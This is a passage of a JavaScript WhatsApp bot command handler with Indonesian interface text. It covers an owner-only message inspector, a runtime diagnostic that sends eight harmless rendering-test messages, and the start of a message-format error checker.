          if (msgObj.height && msgObj.width) lines.push(`│ ⬡ ʀᴇꜱᴏʟᴜꜱɪ : \`${msgObj.width}x${msgObj.height}\``)
          lines.push(`│`)
        }

        // === BUTTONS ===
        const buttons = msgObj.buttons || msgObj.hydratedButtons || msgObj.templateButtons || []
        if (buttons.length > 0) {
          lines.push(`│ ⬡ *𝗕𝗨𝗧𝗧𝗢𝗡𝗦* (${buttons.length})`)
          buttons.slice(0, 5).forEach((b, i) => {
            const label = b.buttonText?.displayText || b.hydratedQuickReplyButton?.displayText || b.quickReplyButton?.displayText || b.callButton?.displayText || b.urlButton?.displayText || b.replyButton?.displayText || JSON.stringify(b).slice(0, 40)
            const id = b.buttonId || b.hydratedQuickReplyButton?.id || b.replyButton?.id || ''
            lines.push(`│ ⬡ [${i+1}] \`${label}\` → id: \`${id}\``)
          })
          lines.push(`│`)
        }

        // === LIST ROWS ===
        const sections = msgObj.sections || []
        if (sections.length > 0) {
          lines.push(`│ ⬡ *𝗟𝗜𝗦𝗧 𝗦𝗘𝗖𝗧𝗜𝗢𝗡𝗦* (${sections.length})`)
          sections.slice(0, 3).forEach(sec => {
            if (sec.title) lines.push(`│ ⬡ 📑 ${sec.title}`)
            ;(sec.rows || []).slice(0, 4).forEach(row => {
              lines.push(`│   ⬡ \`${row.rowId}\` → ${row.title}`)
            })
          })
          lines.push(`│`)
        }

        // === INTERACTIVE / NATIVE FLOW ===
        const nativeFlow = msgObj.nativeFlowMessage || msgObj.interactiveMessage?.nativeFlowMessage
        if (nativeFlow) {
          lines.push(`│ ⬡ *𝗡𝗔𝗧𝗜𝗩𝗘 𝗙𝗟𝗢𝗪*`)
          try {
            const params = JSON.parse(nativeFlow.messageParamsJson || nativeFlow.paramsJson || '{}')
            lines.push(`│ ⬡ ᴘᴀʀᴀᴍꜱ : \`${JSON.stringify(params).slice(0, 100)}\``)
          } catch {}
          ;(nativeFlow.buttons || []).slice(0, 5).forEach((b, i) => {
            lines.push(`│ ⬡ [${i+1}] name: \`${b.name}\``)
            try { lines.push(`│     ᴘᴀʀᴀᴍ: \`${String(b.buttonParamsJson).slice(0, 60)}\``) } catch {}
          })
          lines.push(`│`)
        }

        // === CONTEXT INFO ===
        const innerCtx = msgObj.contextInfo || {}
        if (innerCtx.quotedMessage) lines.push(`│ ⬡ ᴀᴅᴀ ǫᴜᴏᴛᴇᴅ ᴅᴀʟᴀᴍ ᴘᴇꜱᴀɴ ɪɴɪ : \`true\``)
        if (innerCtx.isForwarded) lines.push(`│ ⬡ ꜰᴏʀᴡᴀʀᴅᴇᴅ : \`true\` (score: ${innerCtx.forwardingScore || 0})`)
        if (innerCtx.mentionedJid?.length) {
          const resolvedMentions = await normalizeJidList(sock, innerCtx.mentionedJid)
          lines.push(`│ ⬡ ᴍᴇɴᴛɪᴏɴ : \`${resolvedMentions.map(j => '@'+j.split('@')[0]).join(', ')}\``)
        }
        if (innerCtx.forwardedNewsletterMessageInfo?.newsletterName) lines.push(`│ ⬡ ᴄʜᴀɴɴᴇʟ : ${innerCtx.forwardedNewsletterMessageInfo.newsletterName}`)

        lines.push(`│`)

        // === RAW JSON ===
        const raw = JSON.stringify(quoted, null, 2)
        lines.push(`│ ⬡ *𝗥𝗔𝗪 𝗝𝗦𝗢𝗡*`)
        if (raw.length <= 600) {
          lines.push(`│ \`\`\`${raw}\`\`\``)
        } else {
          lines.push(`│ ⬡ ᴛᴏᴏ ʟᴀʀɢᴇ → ᴅɪᴋɪʀɪᴍ ꜱᴇʙᴀɢᴀɪ ꜰɪʟᴇ .ᴛxᴛ`)
        }
        lines.push(`╰─⬣`)

        const inspectText = lines.join('\n')
        const mentions = quotedSender !== '-' ? [quotedSender] : []

        if (raw.length > 600) {
          // Kirim summary dulu, lalu file raw
          await reply(sock, jid, inspectText, msg, { mentions })
          const rawHeader = `// INSPECT - ${msgType}\n// Sender: ${quotedSender}\n\n`
          await sock.sendMessage(jid, {
            document: Buffer.from(rawHeader + raw, 'utf-8'),
            mimetype: 'text/plain',
            fileName: `inspect_${msgType}_${Date.now()}.txt`,
            caption: `> ⬣ *ʀᴀᴡ ᴊꜱᴏɴ* — ${msgType}`
          }, { quoted: msg })
        } else {
          await reply(sock, jid, inspectText, msg, { mentions })
        }
        await reactDone()
        break
      }

      //---------------------[ JAVACHECK / RTCHECK ] -----------------------\\

      case 'javacheck':
      case 'rtcheck': {
        if (!isOwnerMsg) return reply(sock, jid, `> ⬣ ᴄᴏᴍᴍᴀɴᴅ ɪɴɪ ʜᴀɴʏᴀ ᴜɴᴛᴜᴋ ᴏᴡɴᴇʀ.`, msg)

        // `.rtcheck` polos tetap menjalankan diagnostik runtime lama.
        // Sub-command di bawah menambahkan pengujian pengiriman tanpa menimpa behavior tersebut.
        if (cmd === 'rtcheck') {
          const rtAction = String(args[0] || '').toLowerCase()
          const rtStore = globalThis.__elynnRtcheckSessions ||= new Map()
          const rtSessionKey = `${jid}:${sender}`
          const rtGetLatest = () => rtStore.get(rtSessionKey) || null
          const rtStatusLine = test => {
            if (test.error) return `✕ ${test.index}. ${test.name} — ERROR: ${test.error}`
            if (test.visualVerified) return `✓ ${test.index}. ${test.name} — TERKIRIM + TERVERIFIKASI`
            if (test.sent) return `◌ ${test.index}. ${test.name} — TERKIRIM, BELUM DIREPLY`
            return `– ${test.index}. ${test.name} — BELUM DIJALANKAN`
          }
          const rtSendReport = async (session, heading = 'LAPORAN RTCHECK SEND') => {
            const sent = session.tests.filter(test => test.sent).length
            const failed = session.tests.filter(test => test.error).length
            const verified = session.tests.filter(test => test.visualVerified).length
            const reportButton = new Button(sock)
            reportButton.setTitle(`📡 ${heading}`)
            reportButton.setBody(`ꜱᴇꜱɪ *${session.id}*\nᴛᴇʀᴋɪʀɪᴍ: *${sent}* • ᴇʀʀᴏʀ: *${failed}* • ᴛᴇʀᴠᴇʀɪꜰɪᴋᴀꜱɪ: *${verified}*`)
            reportButton.setFooter(`${session.tests.map(rtStatusLine).join('\n')}\n\nꜱɪɴʏᴀʟ ᴜᴛᴀᴍᴀ ᴀᴅᴀʟᴀʜ ᴇxᴄᴇᴘᴛɪᴏɴ ꜱᴀᴀᴛ ꜱᴇɴᴅᴍᴇꜱꜱᴀɢᴇ/ʀᴇʟᴀʏᴍᴇꜱꜱᴀɢᴇ. ʀᴇᴘʟʏ ᴏᴡɴᴇʀ ʜᴀɴʏᴀ ᴠᴇʀɪꜰɪᴋᴀꜱɪ ᴠɪꜱᴜᴀʟ ᴛᴀᴍʙᴀʜᴀɴ ʙᴀʜᴡᴀ ǫᴜᴏᴛᴇᴅ ᴘᴀʏʟᴏᴀᴅ ᴍᴀꜱɪʜ ᴅᴀᴘᴀᴛ ᴅɪʙᴀᴄᴀ ᴄʟɪᴇɴᴛ.`)
            reportButton.addReply('↻ 𝘁𝗲𝘀 𝘂𝗹𝗮𝗻𝗴', `${prefix}rtcheck send`)
            reportButton.addReply('⌕ 𝗿𝗲𝗽𝗼𝗿𝘁', `${prefix}rtcheck report`)
            await reportButton.send(jid, { quoted: msg })
          }

          if (['send', 'start', 'test'].includes(rtAction)) {
            const session = {
              id: `RT-${Date.now().toString(36).toUpperCase()}`,
              owner: sender,
              jid,
              createdAt: Date.now(),
              tests: []
            }
            rtStore.set(rtSessionKey, session)

            const intro = new Button(sock)
            intro.setTitle('📡 𝗿𝘁𝗰𝗵𝗲𝗰𝗸 𝘀𝗲𝗻𝗱')
            intro.setBody(`ᴍᴇᴍᴜʟᴀɪ *${session.id}* — ᴘᴇɴɢᴜᴊɪᴀɴ ʙᴇʙᴇʀᴀᴘᴀ ꜰᴏʀᴍᴀᴛ ᴘᴇꜱᴀɴ ʏᴀɴɢ ʀᴇʟᴀᴛɪꜰ ʀᴀᴡᴀɴ ɢᴀɢᴀʟ ᴅɪʀᴇɴᴅᴇʀ.`)
            intro.setFooter(`ꜱᴇᴛᴇʟᴀʜ ʀᴀɴɢᴋᴀɪᴀɴ ꜱᴇʟᴇꜱᴀɪ, ʀᴇᴘʟʏ ꜱᴀʟᴀʜ ꜱᴀᴛᴜ ᴘᴇꜱᴀɴ ᴛᴇꜱ ᴅᴇɴɢᴀɴ:\n${prefix}ʀᴛᴄʜᴇᴄᴋ ᴠᴇʀɪꜰʏ\n\nᴛᴇꜱ ꜱᴇɴɢᴀᴊᴀ ᴍᴇᴍᴀᴋᴀɪ ᴘᴀʏʟᴏᴀᴅ ᴠᴀʟɪᴅ ᴘᴀᴅᴀ ʙᴀᴛᴀꜱ ᴀᴍᴀɴ; ꜰɪᴛᴜʀ ɪɴɪ ᴛɪᴅᴀᴋ ᴍᴇɴɢɪʀɪᴍ ꜱᴛʀᴜᴋᴛᴜʀ ᴄʀᴀꜱʜ ᴀᴛᴀᴜ ᴍᴀʟꜰᴏʀᴍᴇᴅ.`)
            intro.addReply('✕ 𝗯𝗲𝗿𝘀𝗶𝗵𝗸𝗮𝗻', `${prefix}rtcheck clear`)
            await intro.send(jid, { quoted: msg })

            const safeImage = config.allmenuImage || config.menuImage || null
            const extThumb = typeof safeImage === 'string' && /^https?:\/\//i.test(safeImage)
              ? { thumbnailUrl: safeImage }
              : {}
            const testDefinitions = [
              {
                name: 'plain text baseline',
                send: () => sock.sendMessage(jid, {
                  text: `[${session.id}] [1/8] ᴘʟᴀɪɴ ᴛᴇxᴛ\nʀᴇᴘʟʏ ᴘᴇꜱᴀɴ ɪɴɪ ʟᴀʟᴜ ᴊᴀʟᴀɴᴋᴀɴ ${prefix}ʀᴛᴄʜᴇᴄᴋ ᴠᴇʀɪꜰʏ.`
                })
              },
              {
                name: 'externalAdReply',
                send: () => sock.sendMessage(jid, {
                  text: `[${session.id}] [2/8] ᴇxᴛᴇʀɴᴀʟ ᴀᴅ ʀᴇᴘʟʏ`,
                  contextInfo: {
                    externalAdReply: {
                      title: '𝗘𝗹𝘆𝗻𝗻 𝗥𝗧𝗖𝗵𝗲𝗰𝗸',
                      body: 'Valid externalAdReply rendering test',
                      sourceUrl: 'https://itselynn.xyz',
                      mediaType: 1,
                      renderLargerThumbnail: false,
                      ...extThumb
                    }
                  }
                })
              },
              {
                name: 'forwarding context',
                send: () => sock.sendMessage(jid, {
                  text: `[${session.id}] [3/8] ꜰᴏʀᴡᴀʀᴅɪɴɢ ᴄᴏɴᴛᴇxᴛ`,
                  contextInfo: {
                    forwardingScore: 1,
                    isForwarded: true
                  }
                })
              },
              {
                name: 'mention context',
                send: () => sock.sendMessage(jid, {
                  text: `[${session.id}] [4/8] ᴍᴇɴᴛɪᴏɴ ᴄᴏɴᴛᴇxᴛ — @${sender.split('@')[0]}`,
                  mentions: [sender]
                })
              },
              {
                name: 'long text boundary',
                send: () => sock.sendMessage(jid, {
                  text: `[${session.id}] [5/8] ʟᴏɴɢ ᴛᴇxᴛ\n` + 'Elynn-RTCheck '.repeat(420)
                })
              },
              {
                name: 'unicode and combining marks',
                send: () => sock.sendMessage(jid, {
                  text: `[${session.id}] [6/8] ᴜɴɪᴄᴏᴅᴇ\n` + 'Elynn ᴇʟʏɴɴ العربية 日本語 Á '.repeat(55)
                })
              },
              {
                name: 'interactive native-flow button',
                send: async () => {
                  const probe = new Button(sock)
                  probe.setTitle(`[${session.id}] 𝗶𝗻𝘁𝗲𝗿𝗮𝗰𝘁𝗶𝘃𝗲`)
                  probe.setBody('[7/8] ɴᴀᴛɪᴠᴇ-ꜰʟᴏᴡ ʙᴀꜱᴇʟɪɴᴇ ʙᴇʀʜᴀꜱɪʟ ᴅɪʙᴜᴀᴛ.')
                  probe.setFooter(`ʀᴇᴘʟʏ ᴋᴀʀᴛᴜ ɪɴɪ ʟᴀʟᴜ ᴋᴇᴛɪᴋ ${prefix}ʀᴛᴄʜᴇᴄᴋ ᴠᴇʀɪꜰʏ. ꜰᴏᴏᴛᴇʀ ɪɴɪ ᴊᴜɢᴀ ᴍᴇɴɢᴜᴊɪ ᴘᴇᴍɪꜱᴀʜᴀɴ ᴛᴇᴋꜱ ᴛᴇʀᴀɴɢ ᴅᴀɴ ᴀʙᴜ-ᴀʙᴜ.`)
                  probe.addReply('⌕ 𝗿𝗲𝗽𝗼𝗿𝘁', `${prefix}rtcheck report`)
                  probe.addUrl('↗ 𝘄𝗲𝗯', 'https://itselynn.xyz', false)
                  return probe.send(jid, { quoted: msg })
                }
              },
              {
                name: 'image plus context metadata',
                send: async () => {
                  if (!safeImage) throw new Error('config.allmenuImage/menuImage tidak tersedia')
                  const imagePayload = Buffer.isBuffer(safeImage) ? safeImage : { url: safeImage }
                  return sock.sendMessage(jid, {
                    image: imagePayload,
                    caption: `[${session.id}] [8/8] ɪᴍᴀɢᴇ + ᴄᴏɴᴛᴇxᴛ`,
                    contextInfo: {
                      externalAdReply: {
                        title: '𝗥𝗧𝗖𝗵𝗲𝗰𝗸 𝗶𝗺𝗮𝗴𝗲 𝘁𝗲𝘀𝘁',
                        body: 'Image caption and external context',
                        sourceUrl: 'https://itselynn.xyz',
                        mediaType: 1,
                        renderLargerThumbnail: false,
                        ...extThumb
                      }
                    }
                  })
                }
              }
            ]

            for (let index = 0; index < testDefinitions.length; index++) {
              const definition = testDefinitions[index]
              const result = {
                index: index + 1,
                name: definition.name,
                sent: false,
                error: null,
                messageId: null,
                visualVerified: false,
                quotedType: null,
                sentAt: Date.now()
              }
              session.tests.push(result)
              try {
                const sentMessage = await definition.send()
                result.sent = true
                result.messageId = sentMessage?.key?.id || null
              } catch (error) {
                result.error = String(error?.message || error || 'Unknown send error').slice(0, 500)
              }
              await new Promise(resolve => setTimeout(resolve, 350))
            }

            await rtSendReport(session)
            await reactDone()
            break
          }

          if (['verify', 'check', 'reply'].includes(rtAction)) {
            const session = rtGetLatest()
            if (!session) {
              const noSession = new Button(sock)
              noSession.setTitle('📡 𝗿𝘁𝗰𝗵𝗲𝗰𝗸 𝘃𝗲𝗿𝗶𝗳𝘆')
              noSession.setBody('ʙᴇʟᴜᴍ ᴀᴅᴀ ꜱᴇꜱɪ ᴘᴇɴɢᴜᴊɪᴀɴ ᴀᴋᴛɪꜰ.')
              noSession.setFooter(`ᴍᴜʟᴀɪ ꜱᴇꜱɪ ᴛᴇʀʟᴇʙɪʜ ᴅᴀʜᴜʟᴜ ᴅᴇɴɢᴀɴ ${prefix}ʀᴛᴄʜᴇᴄᴋ ꜱᴇɴᴅ.`)
              noSession.addReply('▶ 𝗺𝘂𝗹𝗮𝗶', `${prefix}rtcheck send`)
              await noSession.send(jid, { quoted: msg })
              break
            }

            const currentMessage = unwrapMessageContent(msg.message) || {}
            const replyContext = Object.values(currentMessage)
              .map(value => value?.contextInfo)
              .find(context => context?.stanzaId || context?.quotedMessage) || null
            const quotedId = replyContext?.stanzaId || null
            const quotedMessage = replyContext?.quotedMessage || null
            const quotedType = quotedMessage
              ? (Object.keys(unwrapMessageContent(quotedMessage) || {}).find(key => !['messageContextInfo', 'senderKeyDistributionMessage'].includes(key)) || 'unknown')
              : 'quoted-payload-unavailable'
            const test = session.tests.find(item => item.messageId && item.messageId === quotedId)

            if (!test) {
              const verifyFail = new Button(sock)
              verifyFail.setTitle('📡 𝘃𝗲𝗿𝗶𝗳𝗶𝗸𝗮𝘀𝗶 𝘁𝗶𝗱𝗮𝗸 𝗰𝗼𝗰𝗼𝗸')
              verifyFail.setBody('ᴘᴇꜱᴀɴ ʏᴀɴɢ ᴅɪʀᴇᴘʟʏ ʙᴜᴋᴀɴ ʙᴀɢɪᴀɴ ᴅᴀʀɪ ꜱᴇꜱɪ ʀᴛᴄʜᴇᴄᴋ ᴛᴇʀʙᴀʀᴜ, ᴀᴛᴀᴜ ꜱᴛᴀɴᴢᴀɪᴅ ᴛɪᴅᴀᴋ ᴛᴇʀꜱᴇᴅɪᴀ.')
              verifyFail.setFooter(`ꜱᴇꜱɪ ᴀᴋᴛɪꜰ: ${session.id}\nʀᴇᴘʟʏ ꜱᴀʟᴀʜ ꜱᴀᴛᴜ ᴘᴇꜱᴀɴ ʙᴇʀᴛᴀɴᴅᴀ [${session.id}], ʟᴀʟᴜ ᴋᴇᴛɪᴋ ${prefix}ʀᴛᴄʜᴇᴄᴋ ᴠᴇʀɪꜰʏ.`)
              verifyFail.addReply('⌕ 𝗹𝗶𝗵𝗮𝘁 𝗿𝗲𝗽𝗼𝗿𝘁', `${prefix}rtcheck report`)
              await verifyFail.send(jid, { quoted: msg })
              break
            }

            test.visualVerified = true
            test.quotedType = quotedType
            test.verifiedAt = Date.now()
            const verified = new Button(sock)
            verified.setTitle('✓ 𝗿𝘁𝗰𝗵𝗲𝗰𝗸 𝘃𝗲𝗿𝗶𝗳𝗶𝗲𝗱')
            verified.setBody(`ᴛᴇꜱ *${test.index}. ${test.name}* ᴅᴀᴘᴀᴛ ᴅɪʀᴇᴘʟʏ ᴅᴀɴ ᴅɪᴋᴇɴᴀʟɪ.`)
            verified.setFooter(`ꜱᴇꜱꜱɪᴏɴ: ${session.id}\nᴍᴇꜱꜱᴀɢᴇ ɪᴅ: ${test.messageId}\nǫᴜᴏᴛᴇᴅ ᴛʏᴘᴇ: ${quotedType}\n\nɪɴɪ ᴍᴇᴍʙᴜᴋᴛɪᴋᴀɴ ᴘᴀʏʟᴏᴀᴅ ᴛᴇʀꜱᴇᴅɪᴀ ᴅɪ ᴋᴏɴᴛᴇᴋꜱ ʀᴇᴘʟʏ; ᴇxᴄᴇᴘᴛɪᴏɴ ᴘʀᴏꜱᴇꜱ ᴋɪʀɪᴍ ᴛᴇᴛᴀᴘ ᴍᴇɴᴊᴀᴅɪ ɪɴᴅɪᴋᴀᴛᴏʀ ᴋᴇɢᴀɢᴀʟᴀɴ ᴜᴛᴀᴍᴀ.`)
            verified.addReply('⌕ 𝗿𝗲𝗽𝗼𝗿𝘁', `${prefix}rtcheck report`)
            await verified.send(jid, { quoted: msg })
            await reactDone()
            break
          }

          if (['report', 'hasil', 'status'].includes(rtAction)) {
            const session = rtGetLatest()
            if (!session) {
              const noReport = new Button(sock)
              noReport.setTitle('📡 𝗿𝘁𝗰𝗵𝗲𝗰𝗸 𝗿𝗲𝗽𝗼𝗿𝘁')
              noReport.setBody('ʙᴇʟᴜᴍ ᴀᴅᴀ ʟᴀᴘᴏʀᴀɴ ᴘᴇɴɢɪʀɪᴍᴀɴ ᴘᴀᴅᴀ ᴄʜᴀᴛ ɪɴɪ.')
              noReport.setFooter(`ᴊᴀʟᴀɴᴋᴀɴ ${prefix}ʀᴛᴄʜᴇᴄᴋ ꜱᴇɴᴅ ᴜɴᴛᴜᴋ ᴍᴇᴍʙᴜᴀᴛ ꜱᴇꜱɪ ʙᴀʀᴜ.`)
              noReport.addReply('▶ 𝗺𝘂𝗹𝗮𝗶', `${prefix}rtcheck send`)
              await noReport.send(jid, { quoted: msg })
              break
            }
            await rtSendReport(session)
            await reactDone()
            break
          }

          if (['clear', 'reset', 'hapus'].includes(rtAction)) {
            const removed = rtStore.delete(rtSessionKey)
            const cleared = new Button(sock)
            cleared.setTitle('🗑️ 𝗿𝘁𝗰𝗵𝗲𝗰𝗸 𝗰𝗹𝗲𝗮𝗿')
            cleared.setBody(removed ? 'ꜱᴇꜱɪ ʀᴛᴄʜᴇᴄᴋ ᴛᴇʀʙᴀʀᴜ ᴛᴇʟᴀʜ ᴅɪʜᴀᴘᴜꜱ.' : 'ᴛɪᴅᴀᴋ ᴀᴅᴀ ꜱᴇꜱɪ ʀᴛᴄʜᴇᴄᴋ ʏᴀɴɢ ᴘᴇʀʟᴜ ᴅɪʜᴀᴘᴜꜱ.')
            cleared.setFooter(`ᴅɪᴀɢɴᴏꜱᴛɪᴋ ${prefix}ʀᴛᴄʜᴇᴄᴋ ᴘᴏʟᴏꜱ ᴛᴇᴛᴀᴘ ᴛᴇʀꜱᴇᴅɪᴀ ᴅᴀɴ ᴛɪᴅᴀᴋ ʙᴇʀᴜʙᴀʜ.`)
            cleared.addReply('▶ 𝘁𝗲𝘀 𝗯𝗮𝗿𝘂', `${prefix}rtcheck send`)
            await cleared.send(jid, { quoted: msg })
            await reactDone()
            break
          }

          if (rtAction && !['runtime', 'diag', 'diagnostic'].includes(rtAction)) {
            const help = new Button(sock)
            help.setTitle('📡 𝗿𝘁𝗰𝗵𝗲𝗰𝗸 𝗰𝗼𝗺𝗺𝗮𝗻𝗱')
            help.setBody('ᴘɪʟɪʜ ᴍᴏᴅᴇ ʀᴛᴄʜᴇᴄᴋ ʟᴀɴᴊᴜᴛᴀɴ.')
            help.setFooter(`• ${prefix}ʀᴛᴄʜᴇᴄᴋ — ᴅɪᴀɢɴᴏꜱᴛɪᴋ ɪɴᴛᴇʀɴᴀʟ ʟᴀᴍᴀ\n• ${prefix}ʀᴛᴄʜᴇᴄᴋ ꜱᴇɴᴅ — ᴋɪʀɪᴍ ʀᴀɴɢᴋᴀɪᴀɴ ᴛᴇꜱ\n• ${prefix}ʀᴛᴄʜᴇᴄᴋ ᴠᴇʀɪꜰʏ — ʀᴇᴘʟʏ ᴘᴇꜱᴀɴ ᴛᴇꜱ\n• ${prefix}ʀᴛᴄʜᴇᴄᴋ ʀᴇᴘᴏʀᴛ — ʟᴀᴘᴏʀᴀɴ ꜱᴇꜱɪ\n• ${prefix}ʀᴛᴄʜᴇᴄᴋ ᴄʟᴇᴀʀ — ʜᴀᴘᴜꜱ ꜱᴇꜱɪ`)
            help.addReply('▶ 𝘀𝗲𝗻𝗱 𝘁𝗲𝘀𝘁', `${prefix}rtcheck send`)
            help.addReply('⌕ 𝗿𝗲𝗽𝗼𝗿𝘁', `${prefix}rtcheck report`)
            await help.send(jid, { quoted: msg })
            break
          }
        }

        const lines = []
        lines.push(`╭─[ ✦ *𝗝𝗔𝗩𝗔 𝗥𝗨𝗡𝗧𝗜𝗠𝗘 𝗜𝗡𝗦𝗣𝗘𝗖𝗧𝗢𝗥* ]`)

        // === NODE / PROCESS ===
        const mem = process.memoryUsage()
        const toMB = b => (b / 1024 / 1024).toFixed(1) + ' MB'
        lines.push(`│ ⬡ *𝗣𝗥𝗢𝗖𝗘𝗦𝗦*`)
        lines.push(`│   ⬡ ɴᴏᴅᴇ : \`${process.version}\``)
        lines.push(`│   ⬡ ᴘɪᴅ : \`${process.pid}\``)
        lines.push(`│   ⬡ ᴘʟᴀᴛꜰᴏʀᴍ : \`${process.platform}/${process.arch}\``)
        lines.push(`│   ⬡ ʜᴇᴀᴘ ᴜꜱᴇᴅ : \`${toMB(mem.heapUsed)}\``)
        lines.push(`│   ⬡ ʜᴇᴀᴘ ᴛᴏᴛᴀʟ : \`${toMB(mem.heapTotal)}\``)
        lines.push(`│   ⬡ ʀꜱꜱ : \`${toMB(mem.rss)}\``)
        lines.push(`│   ⬡ ᴇxᴛᴇʀɴᴀʟ : \`${toMB(mem.external)}\``)
        lines.push(`│`)

        // === SOCK / WS STATE ===
        const wsState = sock?.ws?.readyState
        const wsStateMap = { 0: 'CONNECTING', 1: 'OPEN', 2: 'CLOSING', 3: 'CLOSED' }
        const connState = sock?.connectionState || 'unknown'
        lines.push(`│ ⬡ *𝗦𝗢𝗖𝗞𝗘𝗧 / 𝗪𝗦*`)
        lines.push(`│   ⬡ ᴡꜱ ꜱᴛᴀᴛᴇ : \`${wsStateMap[wsState] ?? wsState ?? 'N/A'}\``)
        lines.push(`│   ⬡ ᴄᴏɴɴ ꜱᴛᴀᴛᴇ : \`${connState}\``)
        lines.push(`│   ⬡ ᴜꜱᴇʀ ᴊɪᴅ : \`${sock?.user?.id ?? 'N/A'}\``)
        lines.push(`│   ⬡ ᴜꜱᴇʀ ɴᴀᴍᴇ : \`${sock?.user?.name ?? 'N/A'}\``)
        lines.push(`│`)

        // === EVENTS TERDAFTAR ===
        const evNames = sock?.ev?.eventNames?.() || []
        lines.push(`│ ⬡ *𝗘𝗩𝗘𝗡𝗧𝗦 𝗥𝗘𝗚𝗜𝗦𝗧𝗘𝗥𝗘𝗗* (${evNames.length})`)
        if (evNames.length > 0) {
          evNames.slice(0, 12).forEach(e => lines.push(`│   ⬡ \`${e}\``))
          if (evNames.length > 12) lines.push(`│   ⬡ ... +${evNames.length - 12} ʟᴀɪɴɴʏᴀ`)
        } else {
          lines.push(`│   ⬡ ᴛɪᴅᴀᴋ ᴛᴇʀᴅᴇᴛᴇᴋꜱɪ`)
        }
        lines.push(`│`)

        // === AUTH STATE ===
        try {
          const authKeys = sock?.authState?.keys ? Object.keys(sock.authState.keys) : []
          lines.push(`│ ⬡ *𝗔𝗨𝗧𝗛 𝗦𝗧𝗔𝗧𝗘*`)
          lines.push(`│   ⬡ ᴄʀᴇᴅꜱ ᴀᴅᴀ : \`${sock?.authState?.creds ? 'true' : 'false'}\``)
          lines.push(`│   ⬡ ʟɪᴅ ꜱᴜᴘᴘᴏʀᴛ : \`${sock?.signalRepository?.lidMapping ? 'true' : 'false'}\``)
          lines.push(`│   ⬡ ᴋᴇʏ ᴄᴀᴛᴇɢᴏʀɪᴇꜱ : \`${authKeys.length > 0 ? authKeys.join(', ') : 'N/A'}\``)
        } catch(e) {
          lines.push(`│   ⬡ ᴀᴜᴛʜ ʀᴇᴀᴅ ᴇʀʀᴏʀ : \`${e.message}\``)
        }
        lines.push(`│`)

        // === QUEUE / PENDING ===
        const queueSize = sock?.requestTimeoutMs ?? 'N/A'
        lines.push(`│ ⬡ *𝗠𝗜𝗦𝗖*`)
        lines.push(`│   ⬡ ᴛɪᴍᴇᴏᴜᴛ ᴄᴏɴꜰɪɢ : \`${queueSize}ᴍꜱ\``)
        lines.push(`│   ⬡ ᴜᴘᴛɪᴍᴇ : \`${Math.floor(process.uptime())}ꜱ\``)
        lines.push(`╰─⬣`)

        const out = lines.join('\n')
        if (out.length > 600) {
          await reply(sock, jid, lines.slice(0, -1).join('\n') + '\n╰─⬣', msg)
          await sock.sendMessage(jid, {
            document: Buffer.from(out, 'utf-8'),
            mimetype: 'text/plain',
            fileName: `javacheck_${Date.now()}.txt`,
            caption: `> ⬣ *ᴊᴀᴠᴀ ᴄʜᴇᴄᴋ* — ꜰᴜʟʟ ʀᴇᴘᴏʀᴛ`
          }, { quoted: msg })
        } else {
          await reply(sock, jid, out, msg)
        }
        await reactDone()
        break
      }

      //---------------------[ MSGERROR ] -----------------------\\

      case 'msgerror': {
        if (!isOwnerMsg) return reply(sock, jid, `> ⬣ ᴄᴏᴍᴍᴀɴᴅ ɪɴɪ ʜᴀɴʏᴀ ᴜɴᴛᴜᴋ ᴏᴡɴᴇʀ.`, msg)

        const quoted = Object.values(msg.message || {}).map(v => v?.contextInfo?.quotedMessage).find(Boolean) || null
        if (!quoted) return reply(sock, jid, `> ⬣ *ᴍꜱɢᴇʀʀᴏʀ*\n> ⬡ ʀᴇᴘʟʏ ᴘᴇꜱᴀɴ ʏᴀɴɢ ᴍᴀᴜ ᴅɪᴀɴᴀʟɪꜱɪꜱ.`, msg)

        const qType = Object.keys(quoted).filter(k => k !== 'messageContextInfo' && k !== 'senderKeyDistributionMessage')[0] || 'unknown'
        const qObj = quoted[qType] || {}

        const errors = []
        const warnings = []
        const info = []

        // === CEK externalAdReply ===
        const ext = qObj.contextInfo?.externalAdReply
        if (ext) {
          info.push(`ᴀᴅᴀ externalAdReply ᴅᴇᴛᴇᴋꜱɪ`)
          if (!ext.title) errors.push(`externalAdReply.title ᴋᴏꜱᴏɴɢ → ᴛɪᴅᴀᴋ ᴍᴜɴᴄᴜʟ ᴅɪ ᴜꜱᴇʀ`)
          if (!ext.body) warnings.push(`externalAdReply.body ᴋᴏꜱᴏɴɢ → ᴘʀᴇᴠɪᴇᴡ ᴍɪɴɪᴍ`)
          if (!ext.mediaType && !ext.thumbnail) warnings.push(`ᴛᴀɴᴘᴀ mediaType/thumbnail → ʜᴀɴʏᴀ ᴛᴇᴋꜱ ᴘᴏʟᴏꜱ`)
          if (ext.renderLargerThumbnail === undefined) warnings.push(`renderLargerThumbnail ᴛɪᴅᴀᴋ ᴅɪꜱᴇᴛ → ᴅᴇꜰᴀᴜʟᴛ ᴋᴇᴄɪʟ`)
          if (ext.sourceUrl && !ext.sourceUrl.startsWith('https')) errors.push(`sourceUrl ʙᴜᴋᴀɴ https → ᴅɪʙʟᴏᴋɪʀ ᴡᴀ`)
          if (!ext.sourceUrl) warnings.push(`ᴛᴀɴᴘᴀ sourceUrl → ᴛɪᴅᴀᴋ ʙɪꜱᴀ ᴅɪᴋʟɪᴋ`)
        }

        // === CEK BUTTONS ===
        const btns = qObj.buttons || qObj.hydratedButtons || qObj.templateButtons || []
        if (btns.length > 0) {
          info.push(`ᴀᴅᴀ ${btns.length} ʙᴜᴛᴛᴏɴ`)
          if (btns.length > 3) errors.push(`ʙᴜᴛᴛᴏɴ > 3 → ᴍᴀᴋꜱɪᴍᴜᴍ ᴡᴀ ᴀᴅᴀʟᴀʜ 3, ꜱɪꜱᴀɴʏᴀ ʜɪʟᴀɴɢ`)
          btns.forEach((b, i) => {
            const label = b.buttonText?.displayText || b.quickReplyButton?.displayText || ''
            if (label.length > 20) warnings.push(`ʙᴜᴛᴛᴏɴ [${i+1}] ʟᴀʙᴇʟ > 20 ᴋᴀʀ → ᴛᴇʀᴘᴏᴛᴏɴɢ ᴅɪ ᴜɪ`)
            if (!b.buttonId && !b.quickReplyButton?.id) errors.push(`ʙᴜᴛᴛᴏɴ [${i+1}] ᴛᴀɴᴘᴀ ɪᴅ → ᴛɪᴅᴀᴋ ᴛᴇʀᴅᴇᴛᴇᴋꜱɪ ᴅɪ ʜᴀɴᴅʟᴇʀ`)
          })
        }

        // === CEK NATIVE FLOW ===
        const nf = qObj.nativeFlowMessage || qObj.interactiveMessage?.nativeFlowMessage
        if (nf) {
          info.push(`ᴀᴅᴀ nativeFlowMessage`)
          try {
            JSON.parse(nf.messageParamsJson || nf.paramsJson || '{}')
